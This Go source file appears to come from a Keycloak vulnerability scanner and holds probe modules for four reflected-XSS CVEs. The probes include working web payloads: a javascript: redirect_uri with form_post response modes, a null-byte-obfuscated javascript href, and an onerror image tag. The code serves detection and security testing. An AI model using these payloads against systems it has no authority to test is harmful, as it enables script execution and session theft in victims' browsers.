package vuln

import (
	"context"
	"fmt"
	"html"
	"net/url"
	"strings"

	"github.com/hakanyavuz/keyclohack/internal/httpclient"
	"github.com/hakanyavuz/keyclohack/internal/model"
	"github.com/hakanyavuz/keyclohack/internal/module"
)

// stripControl removes ASCII control characters (including NUL) from s.
func stripControl(s string) string {
	return strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f {
			return -1
		}
		return r
	}, s)
}

// executableFormAction reports whether the page contains a form whose action
// attribute starts with a javascript: URI. The value is HTML decoded and
// control characters are removed before the scheme check, mirroring how a
// browser resolves the attribute. Merely reflecting the payload elsewhere on
// the page is not treated as XSS.
func executableFormAction(body string) (string, bool) {
	for _, tag := range formTagRe.FindAllString(body, -1) {
		action, ok := tagAttr(tag, "action")
		if !ok || action == "" {
			continue
		}
		action = strings.ReplaceAll(action, "\x00", "")
		action = html.UnescapeString(action)
		action = stripControl(action)
		normalized := strings.ToLower(strings.TrimSpace(action))
		if strings.HasPrefix(normalized, "javascript:") {
			return action, true
		}
	}
	return "", false
}

// executableAnchor reports whether the page contains an anchor whose href
// resolves to a javascript: URI after NUL stripping and entity decoding.
func executableAnchor(body string) (string, bool) {
	for _, tag := range anchorTagRe.FindAllString(body, -1) {
		href, ok := tagAttr(tag, "href")
		if !ok || href == "" {
			continue
		}
		href = strings.ReplaceAll(href, "\x00", "")
		href = html.UnescapeString(href)
		href = stripControl(href)
		normalized := strings.ToLower(strings.TrimSpace(href))
		if strings.HasPrefix(normalized, "javascript:") {
			return href, true
		}
	}
	return "", false
}

// authEndpointFor returns the realm authorization endpoint (preferring the
// discovery document) or an empty string.
func authEndpointFor(tc *module.Context) string {
	if tc == nil || tc.Target == nil {
		return ""
	}
	realm := tc.Realm()
	if d := tc.Target.Discovery(realm); d != nil && d.AuthorizationEndpoint != "" {
		return d.AuthorizationEndpoint
	}
	return tc.Target.Endpoint(realm, "authorization")
}

func xssInfo(id, name, description string, cvss float64, affected []string, refs []string) module.Info {
	return module.Info{
		ID:          id,
		Name:        name,
		Severity:    model.Medium,
		Category:    "cve",
		CVEs:        nil,
		CVSS:        cvss,
		Affected:    affected,
		Tags:        []string{"keycloak", "cve", "xss", "oauth"},
		Description: description,
		Impact: "An attacker who can make a victim load the crafted Keycloak URL can execute JavaScript in the " +
			"Keycloak origin, steal the authenticated session and act as the victim.",
		Remediation: "Upgrade Keycloak to the fixed release for the referenced CVE. Do not rely on WAF rules " +
			"as a permanent fix.",
		References: refs,
		Authors:    []string{"keyclohack"},
		Source:     "native",
	}
}

// responseModeXSS implements the CVE-2023-6134 and CVE-2023-6927 probes: an
// authorization request that combines a javascript: redirect_uri with a
// form_post response mode, sent both as a single and a duplicated redirect_uri
// parameter (the unauthenticated variant from the cheat sheet).
func responseModeXSS(ctx context.Context, tc *module.Context, m module.Module, responseMode, clientID string) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	authEP := authEndpointFor(tc)
	if authEP == "" {
		return nil, nil
	}
	client := tc.Fork()
	if client == nil {
		client = tc.HTTP
	}
	type probe struct {
		label     string
		redirects []string
	}
	probes := []probe{
		{label: "single redirect_uri", redirects: []string{"javascript:keyclohack()"}},
		{label: "duplicated redirect_uri", redirects: []string{"javascript:keyclohack()", "K"}},
	}
	for _, p := range probes {
		values := url.Values{
			"client_id":     {clientID},
			"redirect_uri":  p.redirects,
			"state":         {randState()},
			"response_mode": {responseMode},
			"response_type": {"code"},
			"scope":         {"openid"},
			"nonce":         {randHex(8)},
		}
		resp, err := client.Get(ctx, authEP+"?"+values.Encode(),
			httpclient.WithNoCache(),
			httpclient.WithFollowRedirects(false),
			httpclient.WithHeader("Accept", "text/html,application/xhtml+xml"))
		if err != nil {
			return nil, nil
		}
		action, ok := executableFormAction(resp.Text())
		if !ok {
			continue
		}
		f := tc.NewFinding(m.Info())
		f.Realm = tc.Realm()
		f.Confidence = model.Certain
		attachEvidence(f, resp)
		f.Evidence = fmt.Sprintf("response_mode=%s probe (%s) rendered a form with action %q; HTTP %d",
			responseMode, p.label, action, resp.Status)
		return []*model.Finding{f}, nil
	}
	return nil, nil
}

func xss6134Info() module.Info {
	return xssInfo(
		"core-xss-cve-2023-6134",
		"CVE-2023-6134: reflected XSS via response_mode=form_post and a javascript redirect_uri",
		"The authorization endpoint reflects a javascript: redirect_uri into an auto-submit form action when "+
			"response_mode=form_post is used, which executes script in the Keycloak origin.",
		5.4,
		[]string{"<23.0.3"},
		[]string{
			"https://github.com/advisories/GHSA-cvg2-7c3j-g36j",
			"https://nvd.nist.gov/vuln/detail/CVE-2023-6134",
		},
	)
}

type xss6134 struct{ module.Base }

func newXSS6134() *xss6134 {
	info := xss6134Info()
	info.CVEs = []string{"CVE-2023-6134"}
	return &xss6134{Base: module.NewBase(info)}
}

func (m *xss6134) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	return responseModeXSS(ctx, tc, m, "form_post", "account")
}

func xss6927Info() module.Info {
	return xssInfo(
		"core-xss-cve-2023-6927",
		"CVE-2023-6927: reflected XSS via response_mode=form_post.jwt and a javascript redirect_uri",
		"Incomplete fix for CVE-2023-6134: response_mode=form_post.jwt also reflects a javascript: redirect_uri "+
			"into an auto-submit form action on affected releases.",
		6.1,
		[]string{"<23.0.4"},
		[]string{
			"https://github.com/advisories/GHSA-9vm7-v8wj-3fqw",
			"https://nvd.nist.gov/vuln/detail/CVE-2023-6927",
		},
	)
}

type xss6927 struct{ module.Base }

func newXSS6927() *xss6927 {
	info := xss6927Info()
	info.CVEs = []string{"CVE-2023-6927"}
	return &xss6927{Base: module.NewBase(info)}
}

func (m *xss6927) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	return responseModeXSS(ctx, tc, m, "form_post.jwt", "account")
}

func xss4137Info() module.Info {
	return xssInfo(
		"core-xss-cve-2022-4137",
		"CVE-2022-4137: reflected XSS via the oauth/oob error parameter (null-byte javascript href)",
		"The out-of-band OAuth error page reflects the error parameter into a link without a correct scheme "+
			"check. A null byte inside a javascript entity bypasses the check on affected releases.",
		6.1,
		[]string{"<20.0.5"},
		[]string{
			"https://github.com/advisories/GHSA-9hhc-pj4w-w5rv",
			"https://nvd.nist.gov/vuln/detail/CVE-2022-4137",
		},
	)
}

type xss4137 struct{ module.Base }

func newXSS4137() *xss4137 {
	info := xss4137Info()
	info.CVEs = []string{"CVE-2022-4137"}
	return &xss4137{Base: module.NewBase(info)}
}

func (m *xss4137) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	realm := tc.Realm()
	oob := tc.Target.RealmPath(realm, "protocol/openid-connect/oauth/oob")
	payload := "<a href=\"javascript&\x00colon;alert(document.domain)\">Return to application</a>"
	query := url.Values{"error": {payload}}
	resp, err := tc.HTTP.Get(ctx, oob+"?"+query.Encode(),
		httpclient.WithNoCache(),
		httpclient.WithFollowRedirects(false),
		httpclient.WithHeader("Accept", "text/html,application/xhtml+xml"))
	if err != nil {
		return nil, nil
	}
	href, ok := executableAnchor(resp.Text())
	if !ok {
		return nil, nil
	}
	f := tc.NewFinding(m.Info())
	f.Realm = realm
	f.Confidence = model.Certain
	attachEvidence(f, resp)
	f.Evidence = fmt.Sprintf("oauth/oob error page rendered an executable anchor href %q; HTTP %d", href, resp.Status)
	return []*model.Finding{f}, nil
}

func xss20323Info() module.Info {
	return xssInfo(
		"core-xss-cve-2021-20323",
		"CVE-2021-20323: reflected XSS in the dynamic client registration error response",
		"A JSON field name submitted to the dynamic client registration endpoint is reflected unescaped into "+
			"an HTML error page on affected releases, allowing script execution in the Keycloak origin.",
		6.1,
		[]string{">=10.0.0 <18.0.0"},
		[]string{
			"https://github.com/advisories/GHSA-m98g-63qj-fp8j",
			"https://nvd.nist.gov/vuln/detail/CVE-2021-20323",
		},
	)
}

type xss20323 struct{ module.Base }

func newXSS20323() *xss20323 {
	info := xss20323Info()
	info.CVEs = []string{"CVE-2021-20323"}
	return &xss20323{Base: module.NewBase(info)}
}

func (m *xss20323) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	realm := tc.Realm()
	marker := "<img src=x onerror=alert(document.domain)>"
	endpoints := []string{
		tc.Target.RealmPath(realm, "clients-registrations/default"),
		tc.Target.RealmPath(realm, "clients-registrations/openid-connect"),
	}
	for _, endpoint := range endpoints {
		body := map[string]any{marker: 1}
		resp, err := tc.HTTP.PostJSON(ctx, endpoint, body,
			httpclient.WithNoCache(),
			httpclient.WithFollowRedirects(false),
			httpclient.WithHeader("Accept", "application/json"))
		if err != nil {
			return nil, nil
		}
		contentType := strings.ToLower(resp.ContentType())
		if !strings.Contains(contentType, "text/html") && !strings.Contains(contentType, "text/xhtml") {
			continue
		}
		if !strings.Contains(resp.Text(), marker) {
			continue
		}
		f := tc.NewFinding(m.Info())
		f.Realm = realm
		f.Confidence = model.Certain
		attachEvidence(f, resp)
		f.Evidence = fmt.Sprintf("dynamic client registration error page reflected the payload unescaped (HTTP %d, %s)",
			resp.Status, resp.ContentType())
		return []*model.Finding{f}, nil
	}
	return nil, nil
}
